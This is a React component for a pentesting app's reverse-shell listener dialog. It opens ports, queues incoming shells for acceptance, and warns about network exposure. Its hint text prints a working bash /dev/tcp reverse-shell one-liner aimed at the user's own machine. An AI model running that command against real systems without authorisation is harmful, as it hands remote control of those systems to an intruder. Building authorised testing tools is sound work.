import { useEffect, useState } from 'react'
import Dialog from './Dialog'
import { licenseMessage } from '../licenseText'
import type { ListenerConnection } from '../../../shared/ipc'

interface Props {
  active: boolean
  onClose(): void
  /** Open a caught connection as a tab. */
  onAttach(c: ListenerConnection): void
}

type Bind = '127.0.0.1' | '0.0.0.0'

/**
 * Reverse-shell listener: opens ports and lists shells that connect back, for
 * authorised testing. A port open to the network holds each shell until the user
 * accepts it; a raw shell can be upgraded to a full terminal from its tab.
 */
export default function ListenersDialog({ active, onClose, onAttach }: Props): React.JSX.Element {
  const [ports, setPorts] = useState<{ port: number; bind: Bind }[]>([])
  const [conns, setConns] = useState<ListenerConnection[]>([])
  const [addresses, setAddresses] = useState<string[]>([])
  const [port, setPort] = useState('4444')
  const [bind, setBind] = useState<Bind>('0.0.0.0')
  const [ask, setAsk] = useState(false)
  const [error, setError] = useState<string | null>(null)
  const network = bind === '0.0.0.0'

  const refresh = (): void => {
    window.fuyplex.listListeners().then(
      (r) => {
        setPorts(r.ports)
        setConns(r.connections)
        setAddresses(r.addresses)
      },
      () => {}
    )
  }
  useEffect(() => {
    if (!active) return
    refresh()
    const t = setInterval(refresh, 2000)
    return () => clearInterval(t)
  }, [active])

  const start = (): void => {
    const n = Number(port)
    if (!Number.isInteger(n) || n < 1 || n > 65535) return setError('Port must be 1-65535')
    setError(null)
    window.fuyplex.startListener(n, bind, network || ask).then(refresh, (e: unknown) => {
      const c = e instanceof Error ? e.message : ''
      setError(
        c.includes('PORT_IN_USE')
          ? `Port ${n} is already in use`
          : (licenseMessage(c) ?? 'Could not open the port')
      )
    })
  }

  const target = network ? (addresses[0] ?? '<your-ip>') : '127.0.0.1'

  return (
    <Dialog active={active} label="Listener" className="listeners-dialog" onEscape={onClose}>
      <h2 className="pane-title">Reverse-shell listener</h2>
      <p className="hint">
        For authorised testing only. Open a port and point a target&apos;s reverse shell at this PC,
        for example{' '}
        <code>
          bash -i &gt;&amp; /dev/tcp/{target}/{port || '4444'} 0&gt;&amp;1
        </code>
        . Upgrade a raw shell to a full terminal from its tab (Terminal menu).
      </p>
      <div className="listener-new">
        <label>
          Port
          <input
            className="field"
            value={port}
            spellCheck={false}
            onChange={(e) => setPort(e.target.value)}
          />
        </label>
        <label>
          Listen on
          <select className="field" value={bind} onChange={(e) => setBind(e.target.value as Bind)}>
            <option value="0.0.0.0">All interfaces (reachable from the network)</option>
            <option value="127.0.0.1">This PC only (127.0.0.1)</option>
          </select>
        </label>
        <button className="primary" onClick={start}>
          Open port
        </button>
      </div>
      {network ? (
        <div className="risk-note" role="note">
          <strong>Open to the network.</strong> Any device that can reach this PC can connect to the
          port, not only your target. Fuyplex holds each shell until you accept it, and shows where
          it comes from. If Windows Firewall asks, allow Fuyplex on private networks only.
          {addresses.length > 0 && (
            <span className="risk-note-line">
              This PC: <span className="mono">{addresses.join(', ')}</span>
            </span>
          )}
        </div>
      ) : (
        <label className="check">
          <input type="checkbox" checked={ask} onChange={(e) => setAsk(e.target.checked)} />
          Ask before opening each shell
        </label>
      )}
      {error && <p className="form-error">{error}</p>}

      <h3 className="pane-subtitle">Open ports</h3>
      {ports.length === 0 && <p className="hint">No port is open.</p>}
      <ul className="listener-ports">
        {ports.map((p) => (
          <li key={p.port}>
            <span className="mono">
              {p.bind}:{p.port}
            </span>
            <span className={'scope-tag' + (p.bind === '0.0.0.0' ? ' network' : '')}>
              {p.bind === '0.0.0.0' ? 'Network' : 'This PC'}
            </span>
            <button onClick={() => void window.fuyplex.stopListener(p.port).then(refresh)}>
              Close
            </button>
          </li>
        ))}
      </ul>

      <h3 className="pane-subtitle">Waiting connections ({conns.length})</h3>
      {conns.length === 0 && (
        <p className="hint">
          Shells on a port that asks wait here until you accept them; others open as a tab straight
          away. A shell nobody accepts is closed after 5 minutes.
        </p>
      )}
      <ul className="listener-conns">
        {conns.map((c) => (
          <li key={c.connId}>
            <span className="mono">
              {c.remote} → :{c.port}
            </span>
            <span className="listener-conn-actions">
              <button
                onClick={() => void window.fuyplex.rejectListener(c.connId).then(refresh, refresh)}
              >
                Reject
              </button>
              <button
                className="primary"
                onClick={() => {
                  onAttach(c)
                  refresh()
                }}
              >
                Accept
              </button>
            </span>
          </li>
        ))}
      </ul>
      <div className="dialog-actions">
        <button className="primary" onClick={onClose}>
          Done
        </button>
      </div>
    </Dialog>
  )
}
